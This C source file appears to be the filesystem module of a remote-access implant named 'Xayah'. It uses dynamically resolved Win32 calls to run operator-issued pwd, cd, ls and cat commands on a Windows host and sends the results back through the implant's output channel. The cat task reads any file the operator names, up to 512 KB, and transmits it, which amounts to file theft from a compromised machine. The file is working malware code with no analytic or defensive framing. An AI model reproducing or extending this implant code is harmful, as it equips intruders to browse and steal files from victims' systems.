/* Fs.c: operator filesystem tasks (pwd, cd, ls, cat) */

#define CAT_READ_CHUNK 4096u
#define CAT_MAX_BYTES  524288u
#include <Xayah.h>
#include <Tasks.h>
#include <Package.h>
#include <Memory.h>

static XAYAH VOID AppendAscii( PCHAR Buf, SIZE_T BufCap, PCHAR Suffix )
{
    SIZE_T at = StringLengthA( Buf );
    SIZE_T sl = StringLengthA( Suffix );
    SIZE_T i;
    if ( at + sl >= BufCap )
        return;
    for ( i = 0; i < sl; i++ )
        Buf[ at + i ] = Suffix[ i ];
    Buf[ at + sl ] = '\0';
}

XAYAH VOID TaskPwd( PXPARSER Parser )
{
    NAMESPACE_XAYAH
    CHAR  buf[ MAX_PATH ];
    DWORD n;

    (void)Parser;
    MemSet( buf, 0, sizeof( buf ) );
    n = Instance->Win32.GetCurrentDirectoryA( MAX_PATH, buf );
    if ( n == 0 || n >= MAX_PATH ) {
        TransmitOutput( XAYAH_CB_ERROR, "pwd: failed", 11 );
        return;
    }
    TransmitOutput( XAYAH_CB_GOOD, buf, (INT)n );
}

XAYAH VOID TaskCd( PXPARSER Parser )
{
    NAMESPACE_XAYAH
    UINT32 len  = 0;
    PCHAR  path = (PCHAR)ParseBytes( Parser, &len );

    if ( ! path || len == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "cd: empty path", 14 );
        return;
    }
    if ( ! Instance->Win32.SetCurrentDirectoryA( path ) ) {
        TransmitOutput( XAYAH_CB_ERROR, "cd: failed", 10 );
        return;
    }
    TransmitOutput( XAYAH_CB_GOOD, "cd: ok", 6 );
}

XAYAH VOID TaskLs( PXPARSER Parser )
{
    NAMESPACE_XAYAH
    UINT32           len     = 0;
    PCHAR            pathIn  = (PCHAR)ParseBytes( Parser, &len );
    CHAR             pattern[ MAX_PATH + 4 ];
    WIN32_FIND_DATAA fd;
    HANDLE           hFind   = INVALID_HANDLE_VALUE;
    PVOID            out     = NULL;
    UINT32           outLen  = 0;
    PCHAR            line;
    UINT32           lineLen;

    MemSet( pattern, 0, sizeof( pattern ) );
    if ( pathIn && len > 0 ) {
        if ( len >= MAX_PATH ) {
            TransmitOutput( XAYAH_CB_ERROR, "ls: path too long", 17 );
            return;
        }
        MemCopy( pattern, pathIn, len );
        if ( pattern[ len - 1 ] != '\\' && pattern[ len - 1 ] != '/' )
            AppendAscii( pattern, sizeof( pattern ), "\\*" );
        else
            AppendAscii( pattern, sizeof( pattern ), "*" );
    } else {
        AppendAscii( pattern, sizeof( pattern ), "*.*" );
    }

    hFind = Instance->Win32.FindFirstFileA( pattern, &fd );
    if ( hFind == INVALID_HANDLE_VALUE ) {
        TransmitOutput( XAYAH_CB_ERROR, "ls: find failed", 15 );
        return;
    }
    do {
        if ( fd.cFileName[ 0 ] == '.' &&
             ( fd.cFileName[ 1 ] == '\0' ||
               ( fd.cFileName[ 1 ] == '.' && fd.cFileName[ 2 ] == '\0' ) ) )
            continue;
        line = fd.cFileName;
        lineLen = (UINT32)StringLengthA( line );
        if ( out )
            out = NtHeapReAlloc( out, outLen + lineLen + 1 );
        else
            out = NtHeapAlloc( outLen + lineLen + 1 );
        if ( ! out ) {
            Instance->Win32.FindClose( hFind );
            TransmitOutput( XAYAH_CB_ERROR, "ls: alloc failed", 16 );
            return;
        }
        MemCopy( (PBYTE)out + outLen, line, lineLen );
        outLen += lineLen;
        ( (PBYTE)out )[ outLen++ ] = '\n';
    } while ( Instance->Win32.FindNextFileA( hFind, &fd ) );

    Instance->Win32.FindClose( hFind );

    if ( outLen == 0 )
        TransmitOutput( XAYAH_CB_INFO, "(empty)", 7 );
    else
        TransmitOutput( XAYAH_CB_GOOD, (PCHAR)out, (INT)outLen );
    if ( out )
        NtHeapFree( out );
}

XAYAH VOID TaskCat( PXPARSER Parser )
{
    NAMESPACE_XAYAH
    UINT32 len   = 0;
    PCHAR  path  = (PCHAR)ParseBytes( Parser, &len );
    HANDLE hFile = INVALID_HANDLE_VALUE;
    PVOID  out    = NULL;
    UINT32 outLen = 0;
    PBYTE  chunk  = NULL;
    DWORD  read   = 0;
    BOOL   trunc  = FALSE;

    if ( ! path || len == 0 ) {
        TransmitOutput( XAYAH_CB_ERROR, "cat: empty path", 15 );
        return;
    }
    if ( ! Instance->Win32.CreateFileA ) {
        TransmitOutput( XAYAH_CB_ERROR, "cat: no CreateFileA", 19 );
        return;
    }

    hFile = Instance->Win32.CreateFileA(
        path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL );
    if ( hFile == INVALID_HANDLE_VALUE ) {
        TransmitOutput( XAYAH_CB_ERROR, "cat: open failed", 16 );
        return;
    }

    chunk = (PBYTE)NtHeapAlloc( CAT_READ_CHUNK );
    if ( ! chunk ) {
        Instance->Win32.CloseHandle( hFile );
        TransmitOutput( XAYAH_CB_ERROR, "cat: alloc failed", 16 );
        return;
    }

    for ( ;; ) {
        if ( ! Instance->Win32.ReadFile( hFile, chunk, CAT_READ_CHUNK, &read, NULL ) || read == 0 )
            break;
        if ( outLen + read > CAT_MAX_BYTES ) {
            read = CAT_MAX_BYTES - outLen;
            trunc = TRUE;
        }
        if ( read == 0 )
            break;
        if ( out )
            out = NtHeapReAlloc( out, outLen + read );
        else
            out = NtHeapAlloc( outLen + read );
        if ( ! out ) {
            Instance->Win32.CloseHandle( hFile );
            NtHeapFree( chunk );
            TransmitOutput( XAYAH_CB_ERROR, "cat: alloc failed", 16 );
            return;
        }
        MemCopy( (PBYTE)out + outLen, chunk, read );
        outLen += read;
        if ( trunc )
            break;
    }

    Instance->Win32.CloseHandle( hFile );
    NtHeapFree( chunk );

    if ( outLen == 0 )
        TransmitOutput( XAYAH_CB_INFO, "(empty)", 7 );
    else if ( trunc )
        TransmitOutput( XAYAH_CB_INFO, (PCHAR)out, (INT)outLen );
    else
        TransmitOutput( XAYAH_CB_GOOD, (PCHAR)out, (INT)outLen );
    if ( out )
        NtHeapFree( out );
}